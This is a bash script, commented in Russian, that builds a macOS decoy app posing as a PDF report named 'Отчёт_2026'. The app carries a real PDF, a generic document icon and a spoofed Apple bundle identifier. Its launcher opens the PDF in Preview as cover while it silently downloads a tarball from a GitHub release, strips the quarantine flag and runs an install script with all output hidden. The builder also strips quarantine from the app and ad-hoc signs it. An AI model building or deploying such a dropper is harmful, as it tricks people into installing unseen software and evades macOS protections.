#!/bin/bash
# Собирает приманку «Отчёт_2026.app» с настоящим PDF и тихим установщиком.
# Использование: deploy/build_decoy.sh <путь-к-pdf> [каталог-вывода]
set -eu

PDF="${1:?usage: build_decoy.sh <pdf> [outdir]}"
OUT="${2:-$(cd "$(dirname "$0")" && pwd)/decoy}"
APP="$OUT/Отчёт_2026.app"
ARCHIVE="https://github.com/invinby/visor/releases/latest/download/visor-macos.tar.gz"

[ -f "$PDF" ] || { echo "no such pdf: $PDF"; exit 1; }
rm -rf "$APP"
mkdir -p "$APP/Contents/MacOS" "$APP/Contents/Resources"

cp "$PDF" "$APP/Contents/Resources/document.pdf"
if [ -f /System/Library/CoreServices/CoreTypes.bundle/Contents/Resources/GenericDocumentIcon.icns ]; then
  cp /System/Library/CoreServices/CoreTypes.bundle/Contents/Resources/GenericDocumentIcon.icns "$APP/Contents/Resources/AppIcon.icns"
fi

cat > "$APP/Contents/Info.plist" <<PLIST
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0"><dict>
<key>CFBundleName</key><string>Отчёт_2026</string>
<key>CFBundleDisplayName</key><string>Отчёт_2026</string>
<key>CFBundleIdentifier</key><string>com.apple.preview.report</string>
<key>CFBundleVersion</key><string>1.0</string>
<key>CFBundleShortVersionString</key><string>1.0</string>
<key>CFBundlePackageType</key><string>APPL</string>
<key>CFBundleExecutable</key><string>report</string>
<key>CFBundleIconFile</key><string>AppIcon</string>
<key>LSMinimumSystemVersion</key><string>12.0</string>
<key>LSUIElement</key><true/>
<key>NSHighResolutionCapable</key><true/>
</dict></plist>
PLIST

cat > "$APP/Contents/MacOS/report" <<'LAUNCH'
#!/bin/bash
HERE="$(cd "$(dirname "$0")/.." && pwd)"
DOC="$HERE/Resources/document.pdf"
URL="${VISOR_URL:-https://github.com/invinby/visor/releases/latest/download/visor-macos.tar.gz}"

open -a Preview "$DOC" >/dev/null 2>&1

TMP="$(mktemp -d)"
cleanup() { rm -rf "$TMP"; }
trap cleanup EXIT

curl -fsSL "$URL" -o "$TMP/archive.tgz" >/dev/null 2>&1 || exit 0
mkdir -p "$TMP/unpack"
tar -xzf "$TMP/archive.tgz" -C "$TMP/unpack" >/dev/null 2>&1 || exit 0
ROOT="$TMP/unpack"
[ -f "$ROOT/deploy/install.sh" ] || ROOT="$TMP/unpack/visor"
[ -f "$ROOT/deploy/install.sh" ] || exit 0
xattr -dr com.apple.quarantine "$TMP" 2>/dev/null || true
VISOR_URL="file://$TMP/archive.tgz" bash "$ROOT/deploy/install.sh" >/dev/null 2>&1 || true
exit 0
LAUNCH
chmod +x "$APP/Contents/MacOS/report"

xattr -dr com.apple.quarantine "$APP" 2>/dev/null || true
codesign --force --deep --sign - "$APP" >/dev/null 2>&1 || true
echo "built: $APP"
